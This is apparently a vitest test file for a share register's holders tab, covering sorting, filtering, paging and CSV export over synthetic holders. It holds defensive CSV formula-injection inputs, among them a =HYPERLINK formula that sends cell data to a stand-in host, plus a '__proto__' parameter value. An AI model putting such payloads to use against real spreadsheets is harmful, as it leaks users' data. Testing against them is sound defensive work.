/**
 * SPEC-0005 DESK CHORE 9 — THE HOLDERS TAB'S PURE FUNCTIONS (the order §0.3,
 * §0.6; the reading's Q1): the sort, the filter, the page cut and the CSV,
 * each a table test over a synthetic register — the hundred-row cut over 237,
 * because the fixture is never history and a register of hundreds is not one
 * it has (the brief §3). No database.
 *
 *   sortHolders — by each of the six columns, both ways; `held` descending the
 *     default; the key ascending as the tiebreak whatever the direction; an
 *     unknown clock last either way.
 *   filterHolders — a substring of the name or of the full key, either case;
 *     a key-only holder found by its key; an empty query keeps every row.
 *   pageOf — 237 rows: 1–100, 101–200, 201–237; a page past the last is the
 *     last; page 0 is the first; none is a page of none.
 *   csvOf — the header, every row given in the order given, the full key, the
 *     figures unformatted, a key-only holder's empty name, RFC 4180's quotes,
 *     `\r\n`, no BOM, no totals.
 *   the parameters — a sort that is not a column is the default; a page that
 *     is not a number is 1.
 *
 *   the agreement — the table's rows the file's first hundred, row for row, through the same filter and sort.
 *
 * COMMITTED RED (desk chore 9, commit 0): the functions are stubs until commit 2 (the CSV's, commit 3).
 */
import { describe, expect, it } from "vitest";
import type { RegisterHolder } from "@/modules/platform";
import {
  CSV_HEADER,
  csvFilename,
  csvOf,
  directionOf,
  filterHolders,
  holdersListing,
  ofIssued,
  pageNumberOf,
  pageOf,
  sortHolders,
  sortOf,
} from "../_components/holders";
import { holdersTabView } from "../_components/words";

const key = (n: number) => `0x${n.toString(16).padStart(64, "0")}`;
const on = (iso: string) => new Date(`${iso}T12:00:00.000Z`);

/** Four holders whose every column orders them differently — so a sort that ignores its key is caught. */
const TOM: RegisterHolder = { accountKey: key(3), party: { kind: "investor", name: "Tom R." }, held: 300n, since: on("2026-09-29"), lastSettled: on("2026-10-02"), settlements: 2 };
const ANNA: RegisterHolder = { accountKey: key(1), party: { kind: "investor", name: "anna b." }, held: 50n, since: on("2026-09-30"), lastSettled: on("2026-09-30"), settlements: 1 };
const FUND: RegisterHolder = { accountKey: key(4), party: { kind: "entity", name: "Riverside, \"the\" Fund" }, held: 120n, since: null, lastSettled: null, settlements: 0 };
const KEY_ONLY: RegisterHolder = { accountKey: key(2), party: { kind: "unknown" }, held: 120n, since: on("2026-10-01"), lastSettled: on("2026-10-05"), settlements: 3 };
const FOUR = [TOM, ANNA, FUND, KEY_ONLY];
const names = (rows: readonly RegisterHolder[]) => rows.map((r) => (r.party.kind === "unknown" ? r.accountKey.slice(-1) : r.party.name));

describe("sortHolders — by each column, both ways, the key as the tiebreak", () => {
  it.each([
    ["held", "desc", ["Tom R.", "2", 'Riverside, "the" Fund', "anna b."]],
    ["held", "asc", ["anna b.", "2", 'Riverside, "the" Fund', "Tom R."]],
    // OF ISSUED IS HELD OVER ONE TOTAL: it sorts as held.
    ["of-issued", "desc", ["Tom R.", "2", 'Riverside, "the" Fund', "anna b."]],
    // A NAME A–Z, EITHER CASE; A KEY-ONLY HOLDER BY ITS KEY (`0x…`, before every letter).
    ["holder", "asc", ["2", "anna b.", 'Riverside, "the" Fund', "Tom R."]],
    ["holder", "desc", ["Tom R.", 'Riverside, "the" Fund', "anna b.", "2"]],
    // AN UNKNOWN CLOCK LAST, EITHER WAY.
    ["since", "asc", ["Tom R.", "anna b.", "2", 'Riverside, "the" Fund']],
    ["since", "desc", ["2", "anna b.", "Tom R.", 'Riverside, "the" Fund']],
    ["last-settled", "desc", ["2", "Tom R.", "anna b.", 'Riverside, "the" Fund']],
    ["last-settled", "asc", ["anna b.", "Tom R.", "2", 'Riverside, "the" Fund']],
    ["settlements", "desc", ["2", "Tom R.", "anna b.", 'Riverside, "the" Fund']],
    ["settlements", "asc", ['Riverside, "the" Fund', "anna b.", "Tom R.", "2"]],
  ] as const)("by %s %s", (sort, dir, expected) => {
    expect(names(sortHolders(FOUR, sort, dir))).toEqual(expected);
  });

  it("breaks a tie by the key, ascending, whichever the direction — the fund and the key-only holder both hold 120", () => {
    expect(sortHolders([FUND, KEY_ONLY], "held", "desc").map((r) => r.accountKey)).toEqual([key(2), key(4)]);
    expect(sortHolders([FUND, KEY_ONLY], "held", "asc").map((r) => r.accountKey)).toEqual([key(2), key(4)]);
  });

  it("returns a new list and leaves the one it was given as it was", () => {
    const given = [...FOUR];
    sortHolders(given, "holder", "asc");
    expect(given).toEqual(FOUR);
  });
});

describe("filterHolders — a substring of the name or the key, either case", () => {
  it.each([
    ["tom", ["Tom R."]],
    ["TOM", ["Tom R."]],
    // TRIMMED: the spaces a person types round a word are not part of it.
    ["  r.  ", ["Tom R."]],
    ["fund", ['Riverside, "the" Fund']],
    // THE KEY, WITH ITS 0x OR WITHOUT: the key-only holder found by its own.
    [key(2), ["2"]],
    [key(2).slice(2), ["2"]],
    ["zzz", []],
    ["", ["Tom R.", "anna b.", 'Riverside, "the" Fund', "2"]],
  ] as const)("%j", (q, expected) => {
    expect(names(filterHolders(FOUR, q))).toEqual(expected);
  });
});

describe("pageOf — a hundred a page over a register of 237", () => {
  const register = Array.from({ length: 237 }, (_, i) => i + 1);
  it.each([
    [1, { from: 1, to: 100, total: 237, earlier: null, later: 2, first: 1, last: 100 }],
    [2, { from: 101, to: 200, total: 237, earlier: 1, later: 3, first: 101, last: 200 }],
    [3, { from: 201, to: 237, total: 237, earlier: 2, later: null, first: 201, last: 237 }],
    // A PAGE PAST THE LAST IS THE LAST; PAGE 0 IS THE FIRST.
    [9, { from: 201, to: 237, total: 237, earlier: 2, later: null, first: 201, last: 237 }],
    [0, { from: 1, to: 100, total: 237, earlier: null, later: 2, first: 1, last: 100 }],
  ] as const)("page %i", (page, expected) => {
    const cut = pageOf(register, page);
    const { first, last, ...facts } = expected;
    expect({ from: cut.from, to: cut.to, total: cut.total, earlier: cut.earlier, later: cut.later }).toEqual(facts);
    expect([cut.rows[0], cut.rows.at(-1), cut.rows.length]).toEqual([first, last, last - first + 1]);
  });

  it("cuts a list of exactly a hundred into one page, and a list of none into a page of none", () => {
    expect(pageOf(register.slice(0, 100), 1)).toMatchObject({ from: 1, to: 100, total: 100, earlier: null, later: null });
    expect(pageOf([], 1)).toEqual({ rows: [], from: 0, to: 0, total: 0, earlier: null, later: null });
  });
});

describe("ofIssued — one decimal, half up, in bigint", () => {
  it.each([
    [300n, 300n, "100.0"],
    [1n, 3n, "33.3"],
    [2n, 3n, "66.7"],
    // HALF UP AT THE TENTH: 1/16 is 6.25% → 6.3.
    [1n, 16n, "6.3"],
    [1n, 2000n, "0.1"],
    [1n, 2001n, "0.0"],
    [0n, 0n, "0.0"],
  ] as const)("%s of %s is %s", (held, issued, expected) => {
    expect(ofIssued(held, issued)).toBe(expected);
  });
});

describe("csvOf — the register as a file (ruling 9.4)", () => {
  it("writes the header, then every row given in the order given — the full key, the figures unformatted, a key-only holder's empty name, RFC 4180's quotes, \\r\\n, no BOM, no totals", () => {
    const rows = sortHolders(FOUR, "held", "desc");
    const csv = csvOf(rows, 590n, 0);
    expect(csv.charCodeAt(0)).not.toBe(0xfeff);
    expect(csv.split("\r\n")).toEqual([
      CSV_HEADER.join(","),
      `Tom R.,${key(3)},300,50.8,2026-09-29,2026-10-02,2`,
      `,${key(2)},120,20.3,2026-10-01,2026-10-05,3`,
      `"Riverside, ""the"" Fund",${key(4)},120,20.3,,,0`,
      `anna b.,${key(1)},50,8.5,2026-09-30,2026-09-30,1`,
      "",
    ]);
    expect(CSV_HEADER.join(",")).toBe("holder,account_key,held,of_issued,since,last_settled,settlements");
  });

  it("writes a figure past a thousand without its grouping, and an asset's decimals as its point", () => {
    const big: RegisterHolder = { ...TOM, held: 1_234_567n };
    expect(csvOf([big], 1_234_567n, 0).split("\r\n")[1]).toBe(`Tom R.,${key(3)},1234567,100.0,2026-09-29,2026-10-02,2`);
    expect(csvOf([big], 1_234_567n, 2).split("\r\n")[1]).toBe(`Tom R.,${key(3)},12345.67,100.0,2026-09-29,2026-10-02,2`);
  });

  // THE REVIEW'S FINDING (desk chore 9, commit 6): a name a spreadsheet would run — an entity's free text, an address a
  // person signed up with — gains the spreadsheet's own text mark; a name that is only text, and every other field, as it was.
  it.each([
    ['=HYPERLINK("https://x.example/?"&B2,"open")', `"'=HYPERLINK(""https://x.example/?""&B2,""open"")"`],
    ["+44 Holdings", "'+44 Holdings"],
    ["-2+3@x.example", "'-2+3@x.example"],
    ["@SUM(A1)", "'@SUM(A1)"],
    ["\tTabbed Ltd", "'\tTabbed Ltd"],
    ["\rReturned Ltd", `"'\rReturned Ltd"`],
    ["Tom R.", "Tom R."],
    ["Riverside = Fund", "Riverside = Fund"],
  ])("a name a spreadsheet would run is made inert: %j", (name, written) => {
    const row: RegisterHolder = { ...TOM, party: { kind: "entity", name } };
    expect(csvOf([row], 300n, 0).split("\r\n")[1]).toBe(`${written},${key(3)},300,100.0,2026-09-29,2026-10-02,2`);
  });

  // A NEGATIVE POSITION — a gap in the projection, an issuer's key no account records — is written, never a 500.
  it("writes a negative position with its sign once, in front — the figure and its share", () => {
    const owing: RegisterHolder = { ...KEY_ONLY, held: -9n };
    expect(csvOf([owing], 100n, 0).split("\r\n")[1]).toBe(`,${key(2)},-9,-9.0,2026-10-01,2026-10-05,3`);
    expect([ofIssued(-9n, 100n), ofIssued(-1n, 3n)]).toEqual(["-9.0", "-33.3"]);
  });

  it("names the file by the asset and the block", () => {
    expect(csvFilename("Walkthrough Ordinaries", 26_513_339n)).toBe("walkthrough-ordinaries-holders-at-26513339.csv");
    expect(csvFilename("Riverside Loan Notes — Series 2!", 2000n)).toBe("riverside-loan-notes-series-2-holders-at-2000.csv");
  });
});

/**
 * THE FILE AND THE TABLE AGREE, ROW FOR ROW (the order §0.6; addendum 1, A): one register, one state — a search
 * that keeps more than a page, a sort by name — through the table's view (`holdersTabView`) and the file's
 * (`csvOf` over `holdersListing`). The table's rows are the file's first hundred, in the same order, key for key
 * and figure for figure; the file carries every row of the view, unpaged.
 */
describe("the file and the table agree, row for row (§0.6)", () => {
  const register: RegisterHolder[] = Array.from({ length: 237 }, (_, i) => ({
    accountKey: key(1000 + i),
    party: i % 50 === 7 ? { kind: "unknown" as const } : { kind: "investor" as const, name: `Holder ${i + 1}` },
    held: BigInt(5000 + ((i * 7919) % 1000)),
    since: i % 3 === 0 ? null : on("2026-09-29"),
    lastSettled: on("2026-10-02"),
    settlements: i % 4,
  }));
  const issued = register.reduce((total, h) => total + h.held, 0n);
  const view = {
    tokenised: true as const, assetId: "a", assetName: "Walkthrough Ordinaries", decimals: 0, declared: 10_000_000n, issuer: "Walkthrough Holdings Ltd",
    cursor: { block: 2000n },
    register: { kind: "read" as const, block: 2000n, basis: "cursor" as const, holders: register, issued, unissued: 10_000_000n - issued },
  };

  it.each([
    { q: "1", sort: "holder", dir: "asc" },
    { q: "", sort: "held", dir: "desc" },
    { q: "", sort: "since", dir: "asc" },
  ] as const)("%j", (asked) => {
    const state = { ...asked, block: null, page: 1 };
    const tab = holdersTabView(view, state, "/o/h/assets/a");
    if (tab.kind !== "register" || tab.table === null || !("rows" in tab.table)) throw new Error("a table");
    const file = csvOf(holdersListing(register, state), issued, 0).split("\r\n").slice(1, -1);
    // UNPAGED: the file is the view whole; the table its first hundred.
    expect(file).toHaveLength(filterHolders(register, asked.q).length);
    expect(file.length).toBeGreaterThan(100);
    expect(tab.table.rows).toHaveLength(100);
    // ROW FOR ROW: the key, the name (empty for a key-only holder), the figures — the table's formatted, the file's not.
    expect(tab.table.rows.map((row) => [row.fullKey, row.held.replaceAll(",", ""), row.ofIssued.replace(/%$/, ""), row.settlements])).toEqual(
      file.slice(0, 100).map((line) => {
        const [, accountKey, held, of, , , settlements] = line.split(",");
        return [accountKey, held, of, settlements];
      }),
    );
    for (const [i, row] of tab.table.rows.entries()) {
      const name = file[i]!.split(",")[0];
      expect(name === "" ? row.name.startsWith("a holder known only by key") : row.name === name, `${i}: ${row.name} / ${name}`).toBe(true);
    }
  });
});

describe("the page's parameters — parsed, never indexed", () => {
  it.each([
    [undefined, "held"],
    ["holder", "holder"],
    ["settlements", "settlements"],
    ["__proto__", "held"],
    ["HELD", "held"],
  ] as const)("?sort=%s is %s", (value, expected) => {
    expect(sortOf(value)).toBe(expected);
  });

  it("?dir= is asc or desc, else the column's first — a name A–Z, the rest largest first", () => {
    expect([directionOf("asc", "held"), directionOf("desc", "holder"), directionOf(undefined, "held"), directionOf("up", "holder")]).toEqual(["asc", "desc", "desc", "asc"]);
  });

  it.each([
    [undefined, 1],
    ["2", 2],
    ["0", 1],
    ["-1", 1],
    ["two", 1],
    ["1e3", 1],
  ] as const)("?page=%s is %i", (value, expected) => {
    expect(pageNumberOf(value)).toBe(expected);
  });
});
